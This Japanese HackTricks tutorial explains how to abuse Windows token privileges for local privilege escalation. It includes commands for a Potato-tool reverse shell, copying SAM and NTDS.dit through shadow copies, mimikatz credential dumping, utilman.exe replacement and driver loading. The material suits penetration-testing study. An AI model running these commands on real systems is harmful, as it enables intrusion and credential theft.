# <span class="translation-source-anchor" id="abusing-tokens"></span>トークンの悪用

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>トークン

**Windowsアクセストークンとは何か分からない場合**は、続行する前にこのページを読んでください:


{{#ref}}
access-tokens.md
{{#endref}}

**すでに保持しているトークンを悪用して、権限を昇格できる場合があります。**

### SeImpersonatePrivilege

この特権を持つプロセスは、トークンへのハンドルを取得できれば、そのトークンを偽装できます（ただし、作成はできません）。Windowsサービス（DCOM）にエクスプロイトに対するNTLM認証を実行させることで、特権トークンを取得できます。これにより、SYSTEM権限でプロセスを実行できるようになります。<sup>[[2]](#references)</sup>この手法は、[JuicyPotato](https://github.com/ohpe/juicy-potato)などのツールで悪用できます。[RogueWinRM](https://github.com/antonioCoco/RogueWinRM)（WinRMが無効になっている必要があります）、[SweetPotato](https://github.com/CCob/SweetPotato)、および[PrintSpoofer](https://github.com/itm4n/PrintSpoofer)。

ループバック接続のみのWebアプリケーションも、ローカルユーザーが、より高い権限のIDで呼び出し元が指定したURLへリクエストを送信する認証済みエンドポイントにアクセスできる場合、別個の強制認証の手掛かりとなることがあります。エンドポイントの認可とURLの制限、実際に送信するクライアントのIDと認証動作、そしてそのクライアントが低権限ユーザーの制御下にあるリスナーに接続できるかどうかを確認してください。`SeImpersonatePrivilege`が有効であること、IISリスナーが存在すること、またはURL取得パラメーターがあることだけでは、特権トークンや権限昇格経路があるとは言えません。この確認は受動的に行い、列挙中に強制認証リクエストを送信しないでください。Microsoftの[クライアント偽装](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation)および[IISアプリケーションプールのID](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)に関するドキュメントを参照してください。

最近のオペレーター向けメモ:

- **JuicyPotatoは旧式です**。Windows 10 1809以降／Server 2019以降では、到達可能なRPC/COMインターフェイスに応じて、**GodPotato**、**SigmaPotato**、**PrintNotifyPotato**、**RoguePotato**、**SharpEfsPotato/EfsPotato**、または**PrintSpoofer**を優先してください。どれを使うかは、どのRPC/COMインターフェイスがまだ到達可能かによります。
- **`LOCAL SERVICE`** または **`NETWORK SERVICE`** として実行されているサービスを侵害し、`whoami /priv`で`SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`のない**フィルターされたトークン**が表示された場合は、まずアカウントの**既定の特権セット**を復元し（たとえば**FullPowers**を使用）、その後にPotato系ツールを再試行してください。<sup>[[3]](#references)</sup>
- 新しいフォークの中には、オリジナルのツールよりオペレーターにとって使いやすいものがあります。たとえば、**SigmaPotato**はリフレクション／メモリ内実行と最新のWindowsとの互換性を追加し、**PrintNotifyPotato**はPrintNotify COMサービスを悪用します。従来のスプーラー経由の手法が無効になっている場合に役立つことがよくあります。

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

これは**SeImpersonatePrivilege**と非常によく似ており、特権トークンを取得するために**同じ方法**を使用します。\
次に、この特権を使うと、新しいプロセスまたは一時停止中のプロセスに**プライマリトークンを割り当てる**ことができます。特権を持つ偽装トークンから、プライマリトークンを派生させることができます（DuplicateTokenEx）。\
このトークンを使うと、'CreateProcessAsUser' で**新しいプロセス**を作成するか、プロセスを一時停止状態で作成して**トークンを設定**できます（一般に、実行中のプロセスのプライマリトークンは変更できません）。<sup>[[2]](#references)</sup>

### SeTcbPrivilege

このトークンを有効にしている場合、**KERB_S4U_LOGON**を使って、資格情報を知らなくても他のユーザーの**偽装トークン**を取得し、トークンに**任意のグループ**（管理者）を追加し、トークンの**整合性レベル**を「**中**」に設定して、このトークンを**現在のスレッド**に割り当てることができます（SetThreadToken）。<sup>[[2]](#references)</sup>

### SeBackupPrivilege

この特権により、システムは任意のファイルに対する**すべての読み取りアクセス**を許可します（読み取り操作に限定）。これは、レジストリから**ローカル Administrator アカウントのパスワードハッシュを読み取る**ために利用されます。その後、そのハッシュを使って「**psexec**」や「**wmiexec**」などのツールを使用できます（Pass-the-Hash 手法）。ただし、この手法は2つの条件のいずれかに該当すると失敗します。Local Administrator アカウントが無効になっている場合、またはリモート接続する Local Administrators から管理者権限を削除するポリシーが適用されている場合です。<sup>[[2]](#references)</sup>\
実際には、最も信頼性の高い組み込みの手順は通常、**VSS + `robocopy /b`** です。シャドウコピーを作成・公開してから、**バックアップ モード**で`SAM`/`SYSTEM`または`NTDS.dit`をコピーします。これによりファイル ACL を回避できます。<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

この特権は、次の方法で**悪用**できます。

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- **IppSec**に従う[https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- または、次の「**Backup Operators による権限昇格**」のセクションで説明されているようにします。


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

この特権により、ファイルのアクセス制御リスト（ACL）にかかわらず、任意のシステムファイルへの**書き込みアクセス**が許可されます。これにより、**サービスの変更**、DLL ハイジャックの実行、Image File Execution Options を使った**デバッガー**の設定など、さまざまな方法で権限昇格を実現できます。<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege は強力な権限で、ユーザーがトークンを偽装できる場合に特に有用ですが、SeImpersonatePrivilege がない場合にも役立ちます。この機能を利用するには、同じユーザーを表し、整合性レベルが現在のプロセス以下であるトークンを偽装できる必要があります。<sup>[[2]](#references)</sup>

**重要なポイント：**

- **SeImpersonatePrivilege を使わない偽装：** 特定の条件下では、SeCreateTokenPrivilege を利用してトークンを偽装し、EoP を実現できます。
- **トークン偽装の条件：** 偽装を成功させるには、対象トークンが同じユーザーに属し、整合性レベルが偽装を試みるプロセスの整合性レベル以下である必要があります。
- **偽装トークンの作成と変更：** ユーザーは偽装トークンを作成し、特権グループの SID（セキュリティ識別子）を追加して強化できます。

### SeLoadDriverPrivilege

この特権により、特定の`ImagePath`および`Type`値を持つレジストリエントリを作成して、プロセスから**デバイスドライバーを読み込み、アンロード**できます。`HKLM`（HKEY_LOCAL_MACHINE）への直接の書き込みアクセスは制限されているため、代わりに`HKCU`（HKEY_CURRENT_USER）を使用できます。ただし、`HKCU`のエントリをカーネルがドライバー構成として認識できるようにするには、特定のパスが必要です。<sup>[[2]](#references)</sup>

現在の攻撃では通常、**BYOVD**（脆弱なドライバーの持ち込み）が使われます。**署名済みだが脆弱な**カーネルドライバーを読み込み、そのIOCTLを使って保護を無効化するか、カーネルコード実行へ移行します。最近のWindows 11／Serverビルドでは、**Microsoftの脆弱なドライバーのブロックリスト**や**HVCI／メモリ整合性**によって、以前から公開されている攻撃手法が機能しなくなることがよくあります。そのため、従来の`szkg64.sys`のような例が、もはや常に信頼できるとは限らない点に注意してください。

このパスは`\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`です。`<RID>`は現在のユーザーの相対識別子です。`HKCU`内にこのパス全体を作成し、次の2つの値を設定する必要があります。<sup>[[2]](#references)</sup>

- `ImagePath`：実行するバイナリへのパス
- `Type`：値は`SERVICE_KERNEL_DRIVER`（`0x00000001`）。

**手順：**

1. 書き込みアクセスが制限されているため、`HKLM`ではなく`HKCU`にアクセスします。
2. `HKCU`内にパス`\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`を作成します。`<RID>`は現在のユーザーの相対識別子を表します。
3. `ImagePath`にバイナリの実行パスを設定します。
4. `Type`に`SERVICE_KERNEL_DRIVER`（`0x00000001`）を設定します。

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

この権限を悪用するその他の方法については、[https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

これは**SeRestorePrivilege**と似ています。主な機能は、プロセスが**オブジェクトの所有権を取得**できるようにすることです。これにより、WRITE_OWNERアクセス権を付与することで、明示的な随意アクセス権が必要となる条件を回避できます。まず対象のレジストリキーの所有権を取得して書き込み可能にし、その後DACLを変更して書き込み操作を許可します。<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

この権限により、メモリの読み書きを含め、他のプロセスを**デバッグ**できます。この権限を利用すれば、ほとんどのウイルス対策ソフトやホスト侵入防止ソリューションを回避できる、さまざまなメモリインジェクション手法を実行できます。<sup>[[2]](#references)</sup>

最新のWindowsでは、`SeDebugPrivilege`があれば通常、**保護されていないSYSTEMプロセス**を開いてトークンを複製できます。ただし、**LSASS**にアクセスできる**保証はありません**。**RunAsPPL／LSA Protection**が有効な場合、`SeDebugPrivilege`があっても、保護されていないプロセスからLSASSを読み取ったり、LSASSにインジェクトしたりすることはできません。その場合は、別のPPL保護されていないSYSTEMプロセスからトークンを窃取するか、`procdump`が使えると決めつけずに、PPLバイパス／BYOVDと組み合わせてください。`SeDebugPrivilege`と`SeImpersonatePrivilege`を使ったトークン複製の詳しい例は、[こちらのページ](sedebug-+-seimpersonate-copy-token.md)をご覧ください。

#### <span class="translation-source-anchor" id="dump-memory"></span>メモリをダンプする

[SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)の[ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump)を使って、**プロセスのメモリを取得**できます。具体的には、これは**Local Security Authority Subsystem Service（**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**）** プロセスに適用できます。このプロセスは、ユーザーがシステムへのログインに成功すると、ユーザーの認証情報を保存する役割を担います。

その後、このダンプをmimikatzに読み込ませると、パスワードを取得できます。

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

以前に保存された読み取り可能なLSASSダンプが、現在のアカウントに保護されたライブプロセスを取得する権限がなくても利用できる場合があります。ダンプファイルやそれらしい名前のアーカイブは、あくまで手掛かりとして扱ってください。アクセス権と内容を確認したうえで、復元された認証情報が今も有効か、より高い権限のコンテキストを与えるかを評価してください。ファイル名だけでは、アーカイブにダンプが含まれていることや、認証情報を再利用できることの証明にはなりません。

#### <span class="translation-source-anchor" id="rce"></span>リモートコード実行

`NT SYSTEM`シェルを取得するには、次の方法が使えます。

- [**SeDebugPrivilege-Exploit (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilegePoC (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1（PowerShellスクリプト）**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

この権限（ボリュームのメンテナンスタスクの実行）は、特権を要するボリューム操作に利用できますが、それだけで読み取り可能なrawボリュームハンドルや任意のファイルへのアクセスが保証されるわけではありません。デバイスACL、トークンの状態、Windowsのバージョン、要求する操作も関係します。許可されたボリューム制御操作によって、代わりにファイルシステムのACLが変更される場合があります。これは変更を伴い、ボリューム全体に影響する可能性のある操作です。CAホストでは、証明書の悪用にも利用可能な秘密鍵の素材へのアクセスが必要です。また、EFSで保護されたファイルの復号には、認可された復号鍵または回復鍵が必要です。詳しい前提条件については、以下を参照してください。<sup>[[5]](#references)</sup>

詳しい手法と緩和策については、以下を参照してください。

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>権限を確認する

```
whoami /priv
```

**Disabledとして表示されるトークン**は通常有効化できるため、_Enabled_ と _Disabled_ の両方の権限を悪用できることがよくあります。

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>すべてのトークンを有効にする

無効になっている権限がある場合は、スクリプト[**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1)を使ってすべてのトークンを有効にできます。

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

または、この[**投稿**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/)に埋め込まれている**スクリプト**を使用できます。

## <span class="translation-source-anchor" id="table"></span>表

トークンの特権に関する完全版チートシートは[https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin)にあります。以下の概要では、その特権を直接悪用して管理者セッションを取得する方法、または機密ファイルを読み取る方法のみを紹介します。<sup>[[1]](#references)</sup>

| 特権                  | 影響      | ツール                    | 実行経路                                                                                                                                                                                                                                                                                                                                     | 備考                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**管理者**_ | サードパーティ製ツール          | _「ユーザーがトークンを偽装し、potato.exe、rottenpotato.exe、juicypotato.exe などのツールを使って NT SYSTEM に権限昇格できるようになります」_                                                                                                                                                                                                      | 更新してくださった[Aurélien Chalot](https://twitter.com/Defte_)に感謝します。近いうちに、より手順書らしい内容に書き直してみます。                                                                                                                                                                                         |
| **`SeBackup`**             | **脅威**  | _**組み込みコマンド**_ | `robocopy /b`、または SeBackup に対応した専用のコピー用ヘルパーを使って、機密ファイルを読み取ります。                                                                                                                                                                                                                                                                 | <p>- `SAM`/`SYSTEM`、`SECURITY`、`NTDS.dit`、場合によっては`%WINDIR%\MEMORY.DMP`にも有効です。<br><br>- `robocopy`は手軽ですが、ロック中または使用中のファイルには、専用の SeBackup 用コマンドレット/API のほうが柔軟に対応できる場合がよくあります。</p>                                                                                                   |
| **`SeCreateToken`**        | _**管理者**_ | サードパーティ製ツール          | `NtCreateToken`を使って、ローカル管理者権限を含む任意のトークンを作成します。                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**管理者**_ | **PowerShell**          | **非PPL**の SYSTEM トークンを複製するか、保護されていないプロセスからメモリをダンプします。                                                                                                                                                                                                                                                                 | <p>RunAsPPL/LSA Protection が有効な場合、LSASS のダンプは一般にブロックされます。</p><p>スクリプトは[FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)にあります。</p>                                                                                                               |
| **`SeImpersonate`**        | _**管理者**_ | サードパーティ製ツール          | **Potato 系**ツール／名前付きパイプの偽装を使って SYSTEM としてプロセスを起動します（`PrintSpoofer`、`RoguePotato`、`GodPotato`、`SigmaPotato`、`PrintNotifyPotato`など）。                                                                                                                                                                                    | <p>IIS APPPOOL、MSSQL、スケジュールされたタスクなどのサービスアカウントや、すでに `SeImpersonatePrivilege` を持つコンテキストで特に実用的です。</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**管理者**_ | サードパーティ製ツール          | <p>1. 署名済みだが脆弱なカーネルドライバーを読み込む（BYOVD）<br>2. ドライバーの IOCTL を使ってカーネルの読み書きを行い、セキュリティツールを無効化するか、SYSTEM に昇格する<br><br>または、この権限を使って <code>fltMC</code> 組み込みコマンドでセキュリティ関連ドライバーをアンロードできます。例：<code>fltMC sysmondrv</code></p>                     | <p>最新の Windows では、<code>szkg64.sys</code>などの古い公開ドライバーが、脆弱なドライバーのブロックリストや HVCI によってブロックされるケースが増えています。</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**管理者**_ | **PowerShell**          | <p>1. SeRestore 権限が有効な状態で PowerShell/ISE を起動します。<br>2. <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>で権限を有効にします）。<br>3. utilman.exe を utilman.old に名前変更します<br>4. cmd.exe を utilman.exe に名前変更します<br>5. コンソールをロックして Win+U を押します</p> | <p>一部のウイルス対策ソフトウェアに攻撃を検出される可能性があります。</p><p>別の方法として、同じ権限を使って「Program Files」に保存されているサービスバイナリを置き換えます</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**管理者**_ | _**組み込みコマンド**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. cmd.exe を utilman.exe に名前変更します<br>4. コンソールをロックして Win+U を押します</p>                                                                                                                                       | <p>一部のウイルス対策ソフトウェアに攻撃を検出される可能性があります。</p><p>別の方法として、同じ権限を使って「Program Files」に保存されているサービスバイナリを置き換えます。</p>                                                                                                                                                           |
| **`SeTcb`**                | _**管理者**_ | サードパーティ製ツール          | <p>トークンを操作して、ローカル管理者権限を含めます。SeImpersonate が必要な場合があります。</p><p>要検証。</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [gtworek/Priv2Admin - Windows の権限から管理者権限への昇格手順](https://github.com/gtworek/Priv2Admin)
- [2] [LPE のためのトークン権限の悪用](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Privileges を返してくれませんか!？](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy（`/b` バックアップモードではファイル／フォルダーの ACL チェックを回避）](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – ボリュームの保守タスクを実行する（SeManageVolumePrivilege）](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate（SeManageVolumePrivilege → CA キーの持ち出し → Golden Certificate）](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
